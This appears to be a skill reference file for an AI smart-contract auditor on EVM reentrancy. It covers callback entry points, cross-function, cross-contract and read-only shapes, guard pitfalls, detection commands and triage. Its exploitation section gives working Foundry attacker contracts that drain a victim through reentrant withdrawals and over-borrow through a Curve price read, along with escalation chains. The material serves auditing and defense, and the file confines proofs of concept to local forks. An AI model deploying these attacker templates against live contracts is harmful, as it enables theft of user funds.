---
name: reentrancy
description: "EVM reentrancy: classic, cross-function, cross-contract and read-only (Curve/Balancer), callback hooks (ERC777/721/1155), proxies, transient-storage guard pitfalls, CEI violations; Foundry fork PoC."
---

# Reentrancy

Reentrancy is any case where an external call hands control to an attacker (or an attacker-influenced
contract) **while the protocol's state is inconsistent**, and the attacker uses that window to act on the stale
state. It is real when it moves funds (drain, double-withdraw, mint-without-pay, bad debt via inflated price) or
freezes them. It is noise when the only callee is a trusted immutable contract with no hooks, when the state
that is stale is not used by anything reachable, or when the "reentry" only lets a user act on their own balance
consistently. Read `solidity_vulnerabilities` for the class table, `defi_exploits` for the
price/oracle consequences, `smart_contract_audit` for the fork-PoC workflow.

Related: `upgradeable_proxies` (guard state in proxies), `access_control_initialization` (multicall/delegatecall).

## 1. Where control leaves your contract

Every one of these is a reentry point. Enumerate them per function before reasoning about state:

| Source of control transfer | Callback the attacker gets |
|---|---|
| `addr.call{value:}("")`, `.transfer` (2300 gas, blocks most reentry but breaks on EIP-1884/Istanbul repricing), `.send` | `receive()` / `fallback()` |
| ERC777 `send`/`transfer`/`burn`, token with `tokensToSend` / `tokensReceived` (registered in ERC1820) | hook **before** balance update (`tokensToSend`) and after (`tokensReceived`) — imBTC, sBTC, Lendf.me class |
| ERC721 `safeTransferFrom` / `safeMint` / `_safeMint` | `onERC721Received` on the recipient |
| ERC1155 `safeTransferFrom`/`safeBatchTransferFrom` | `onERC1155Received`/`onERC1155BatchReceived` |
| ERC1363 `transferAndCall`, ERC677 `transferAndCall` | `onTransferReceived` / `onTokenTransfer` |
| ERC4626/ERC20 with transfer hooks (fee-on-transfer, rebasing, "callback tokens" like some bridged/LST tokens) | arbitrary code in `transfer` |
| Flash-loan callbacks (`onFlashLoan`, `executeOperation`, `uniswapV3FlashCallback`, `receiveFlashLoan`) | attacker runs code mid-protocol with borrowed funds |
| Uniswap v3 swap callbacks, v4 hooks (`beforeSwap`/`afterSwap`/`beforeAddLiquidity`...), unlock callback | hook contract chosen by pool creator = attacker |
| Pool/oracle/router address that is user-supplied or upgradeable | any code |
| `delegatecall` to user/upgradeable target | any code *with your storage* |
| ETH sent via `selfdestruct` | no callback, but forces balance (breaks `address(this).balance` accounting) |
| Governance/`execute`/`multicall`/`permit`-then-call helpers | arbitrary target |

The attacker needs a contract (to implement the callback). EOAs have no hooks — if the only reachable callee is
an EOA-controlled address, reentrancy through it is impossible unless a token/hook contract is in the path.

## 2. Reentrancy shapes

### 2.1 Classic (single function)
State update after the call:
```solidity
function withdraw(uint a) external {
    require(bal[msg.sender] >= a);
    (bool ok,) = msg.sender.call{value: a}("");   // callback re-enters withdraw
    require(ok);
    bal[msg.sender] -= a;                          // too late
}
```
Fix: checks-effects-interactions (CEI) — decrement first — and/or `nonReentrant`.

### 2.2 Cross-function
`withdraw()` is guarded, but `transfer()`/`redeem()`/`borrow()` reads the same not-yet-updated `bal`. The
callback calls the *other* function. A guard on one function protects only that function: the attacker
enters via A (guarded, lock taken) → callback → B (unguarded). Even with the same modifier on both, a guard that
is per-function (e.g. a boolean checked only in A) fails. Look for functions that read the variable the first one
updates **after** the call.

### 2.3 Cross-contract
Two contracts of the same protocol share state through calls: vault ↔ strategy, pool ↔ gauge, market ↔ controller.
Each has its own `nonReentrant` lock, so reentering from contract A into contract B is allowed, and B reads A's
half-updated state (shares minted but assets not yet moved, `totalSupply` updated before `totalAssets`, debt
recorded before collateral). Also: guard exists on the pool but the *router/periphery* that holds user balances
has none (Fei/Rari/Cream-style cToken markets: `borrow` in market X reentered to `exitMarket`/`borrow` in market Y
before X's accounting updates — the Comptroller liquidity check read stale borrows).

## 3. Guard design pitfalls (why `nonReentrant` on one function is not enough)

1. **Missing on siblings.** Every function that reads or writes the shared state and is externally callable needs the guard — including `view`s consumed by other protocols (use a read-only guard that reverts if locked: OZ `_reentrancyGuardEntered()` check in the view, or Balancer's `ensureNotInVaultContext`).
2. **Per-contract, not per-system.** Cross-contract flows need a shared lock (single entry via one contract, or a global lock like Uniswap v4's `unlock`/Balancer Vault lock).
3. **`nonReentrant` + `internal` calls.** `nonReentrant` functions calling each other revert themselves (legit DoS bug); the "fix" (removing the guard from one) opens a hole.
4. **Guard not applied on fallback/receive paths** (e.g. `receive()` credits ETH without lock while a guarded function is mid-flight).
5. **Guard scope in proxies/delegatecall.** The lock lives in the proxy's storage; two implementations behind separate proxies do not share a lock. Delegatecalled libraries/modules (diamond facets) that use their own slot or different `ReentrancyGuard` namespaces get **independent** locks. Storage-based guard in an upgradeable contract needs an initialized `_status` (OZ upgradeable `__ReentrancyGuard_init`); uninitialized `_status == 0` is a different value than `_NOT_ENTERED = 1` in old OZ versions (0.8.x ≤ 4.x guard compares to `_ENTERED` so works, but custom guards comparing to `_NOT_ENTERED` revert or skip).
6. **Gas-refund-optimized guards** that store `2`/`1` are fine; ones that `SSTORE` 0→1 inside a call with limited gas stipend can revert (2300-gas `.transfer` receivers).
7. **Reverts hide partial state.** A guard flag set in a frame that is later caught by `try/catch` is rolled back with the frame (storage and transient), so a failed inner call may re-enable reentry for the outer frame.

## 4. Detection

```bash
# Slither detectors (run on the rebuilt project or via sourcify-<chain>:<addr>)
slither . --detect reentrancy-eth,reentrancy-no-eth,reentrancy-benign,reentrancy-events,reentrancy-unlimited-gas
slither . --print function-summary   # who is external, who writes state after external calls
slither . --print vars-and-auth
# semgrep (if rules are available), or grep cues:
grep -rnE "\.call\{|\.call\(|safeTransfer|_safeMint|safeTransferFrom|onFlashLoan|tokensReceived|onERC1155|functionCall|sendValue" src
grep -rnE "nonReentrant|ReentrancyGuard|_status|tstore|transient" src
```

Manual: for every function, list (a) external calls, (b) state written *after* each call, (c) state read
*after* each call, (d) every other externally callable function (including views used by integrators) that reads
state touched in (b). Any hit where the attacker controls the callee or the token = candidate.

## 5. Exploitation — Foundry fork PoC

Attacker contract, minimal ETH-callback template (adapt the callee/hook):
```solidity
contract Attacker {
    IVictim v; uint256 depth;
    constructor(IVictim _v) { v = _v; }
    function attack() external payable {
        v.deposit{value: msg.value}();
        v.withdraw(msg.value);                 // enters; callback below re-enters
    }
    receive() external payable {               // or onERC721Received / tokensReceived / onFlashLoan
        if (address(v).balance >= 1 ether && depth++ < 20) v.withdraw(1 ether);
    }
}
contract PoC is Test {
    function test_reenter() public {
        vm.createSelectFork(vm.envString("RPC"), BLOCK);   // forge test --fork-url $RPC --fork-block-number N
        IVictim v = IVictim(VICTIM);
        Attacker a = new Attacker(v);
        deal(address(this), 1 ether);
        uint before_ = address(v).balance;
        a.attack{value: 1 ether}();
        assertGt(address(a).balance, 1 ether);              // profit > deposit
        emit log_named_uint("drained", before_ - address(v).balance);
    }
}
```

Read-only reentrancy PoC (Curve-style): in the callback of `pool.remove_liquidity(amount, mins, true /*use_eth*/)`
call the **victim** (lender/vault) action that reads `get_virtual_price()` — `borrow`, `liquidate`, `mint`, `deposit` —
and assert the value/borrow differs from the post-call value:
```solidity
receive() external payable {
    uint vpMid = pool.get_virtual_price();      // inconsistent
    victim.borrowAgainstLP(lp, maxBorrow(vpMid)); // over-borrow / mis-liquidate
}
// after remove_liquidity completes: vpEnd = pool.get_virtual_price(); assertTrue(vpMid != vpEnd)
```
Use `deal(address(lp), attacker, amt)` or acquire LP via the real pool on the fork; the PoC runs only on
the fork (`anvil --fork-url`), never broadcast. Flash-loan scaffolding if capital is required: Aave/Balancer
`flashLoan` → logic in callback → repay; keep the fork block fixed.

Escalation: reentry → inflate share price / mint unbacked → borrow/drain other markets; multiple reentry depths
until pool dry; combine with oracle (read-only) for bad debt; combine with `multicall` so the lock state is
shared; combine with callback tokens listed as collateral.

Vulnerable → fixed:
```solidity
// fixed: CEI + guard, and views used by integrators check lock
function withdraw(uint a) external nonReentrant { bal[msg.sender] -= a; (bool ok,) = msg.sender.call{value:a}(""); require(ok); }
function getRate() external view returns (uint) { require(!_reentrancyGuardEntered(), "locked"); return _rate(); }
```

## 6. Variants and version notes
- Transient storage (EVM `cancun`): inline `tload/tstore` from Solidity 0.8.24, `transient` variables from 0.8.28; OZ 5.1+ ships `ReentrancyGuardTransient`. OZ 4.x `ReentrancyGuard` is storage-based (`_status` 1/2). With via-IR on 0.8.28 to 0.8.33, check how a `delete` of a transient lock was compiled (wrong-opcode bug, fixed in 0.8.34).
- `.transfer`/`.send` no longer rule out reentrant writes: 2300 gas is enough for `tstore`, so a protocol relying on transient flags can be changed from a `receive()`.
- Vyper `@nonreentrant("lock")` bug in compilers 0.2.15, 0.2.16, 0.3.0 (storage slot of the guard was mis-allocated; keys reused/removed) — the July 2023 Curve/Alchemix/JPEG'd pools; check `vyper` version in verified metadata. Fixed guards from 0.3.1.
- L2s: ETH transfer callback semantics are the same; the 2300 stipend can fail on chains that meter gas differently (zkSync Era).
- Solana/Move do not have this EVM callback shape (CPI reentrancy is bounded) — see `solana_programs`.
- OpenZeppelin: `Address.sendValue` forwards all gas; `SafeERC20.safeTransfer` calls token (hook tokens). `ERC4626` virtual shares do not stop reentrancy.
- Pre-0.8 `.transfer` is not a reentrancy defense forever: gas repricing hard forks and `gasleft`-based stipends changed viability; do not accept "2300 gas stops reentry" as mitigation if the callee is a smart wallet that can be topped up via warm access lists/EIP-2930.

## 7. Tooling in the sandbox
```bash
slither <path|sourcify-1:0xADDR> --detect reentrancy-eth,reentrancy-no-eth,reentrancy-benign --json r.json
slither . --print call-graph          # then inspect external-call edges
forge test --fork-url $RPC --fork-block-number N --match-test test_reenter -vvvv
forge test --match-contract Invariant --fuzz-runs 5000      # invariant handlers with a hostile callback contract
echidna . --contract Harness --config echidna.yaml          # callback-capable attacker in harness
medusa fuzz
halmos --contract Harness --function check_noReentryProfit  # bounded symbolic for small functions
cast call $POOL "get_virtual_price()(uint256)" --rpc-url $RPC --block N   # read-only inspection
cast 4byte-calldata $CALLDATA ; cast sig "onFlashLoan(address,address,uint256,uint256,bytes)"
```
All reads are RPC `eth_call`s or local forks; nothing is broadcast. No missing tools identified for this class.

## 8. Proof standard and triage
- Control: the same test with the callback doing nothing (no re-entry) shows no gain.
- Must show profit/loss or freeze in a fork test: attacker balance up (net of deposit and fees), protocol balance down, or the invariant (`sum(shares)*price <= assets`) broken. A trace showing "re-entered" without effect is not a finding.
- Severity: direct drain / bad debt = Critical/High; read-only reentrancy needs a **real consumer** in scope with a profitable sequence (otherwise Medium/Low or "integration risk"; most programs reject theoretical reads without an in-scope consumer). Mint-cap bypass for NFT = Medium typically; griefing/DoS via guard misuse = Low/Medium.
- Common invalid reasons: callee is a trusted immutable token with no hooks (USDC, WETH); protocol only supports whitelisted non-hook tokens (and the whitelist is admin-controlled); amounts are bounded by a later check (`require(balance after >= expected)`); needs governance/admin; centralised token with blacklist; uses `transfer` and the recipient cannot be a contract that benefits; reentrant read has no in-scope consumer; known issue in prior audits; theoretical without PoC.
- Always run PoCs only on a local fork; never against live contracts.

## Tells from real findings
- Read-only reentrancy on Curve `get_virtual_price` used as collateral oracle: attacker re-enters during `remove_liquidity` (ETH callback), reads deflated/inflated price. (Sherlock Sentiment 2022-12, issue #20 by Bahurum) and ChainSecurity's disclosure/post-mortem "Curve LP Oracle Manipulation" (affected many lenders; mitigation was to call a nonReentrant Curve function before reading the price).
- Balancer view-only reentrancy via ETH `exitPool`: BPT burned before Vault balances update → inflated BPT rate, collateral over-valued. (Incident: Sentiment, 2023-04-04, ~$1M bad debt reported secondhand; fix = `ensureNotInVaultContext`.) dForce Network (Arbitrum/Optimism, Feb 2023) same read-only class on Curve LP (reported ~$3.7M, funds later returned). I could not verify loss figures against primary postmortems.
- ERC777 hook reentrancy on a lender that treated tokens as plain ERC20: `tokensToSend` runs before balance decrement; imBTC on Uniswap V1 and Lendf.me (Incident: Lendf.me, April 2020, ~$25M) — classic ERC777 CEI.
- Cross-contract cToken markets: borrow/exitMarket reentrancy against Comptroller liquidity checks with callback tokens (Incident: Cream Finance AMP/ERC777 market, Aug 2021, ~$18.8M; Rari/Fei Fuse markets, Apr 2022, ~$80M).
- Vyper compiler guard bug: `@nonreentrant` keys mis-allocated in 0.2.15/0.2.16/0.3.0 → reentrancy in Curve factory pools (Incident: Curve/Alchemix/JPEG'd/Metronome, July 2023, ~$70M).
- ERC777/ERC721 `_safeMint` callback to bypass mint caps/limits is a recurring Code4rena Medium/High on NFT sales — grep `_safeMint` and compare against where `totalSupply`/`minted[]` is updated.
- Transient-storage guard misuse (not clearing / clearing outer lock inside multicall; delegatecall slot collision) documented in audit guides (EIP-1153 security write-ups, 2024–2025) — treat as an emerging finding class on Cancun-era contracts.

## Reference files

Longer material moved out of this file word for word. Load one when you need it, e.g. `references/reentrancy_shapes.md`:

- `references/reentrancy_shapes.md` — the rest of "2. Reentrancy shapes": 2.4 Read-only reentrancy; 2.5 Callback-driven (ERC721/1155/777, hooks); 2.6 Balance-based accounting + reentry.
- `references/guard_design_pitfalls_why_nonree.md` — the rest of "3. Guard design pitfalls (why `nonReentrant` on one function is not enough)": Transient storage (EIP-1153, Cancun, Solidity ≥ 0.8.24 / OZ ; CEI violations hidden in libraries/modifiers.
- `references/detection.md` — the rest of "4. Detection" (the later part of that section).
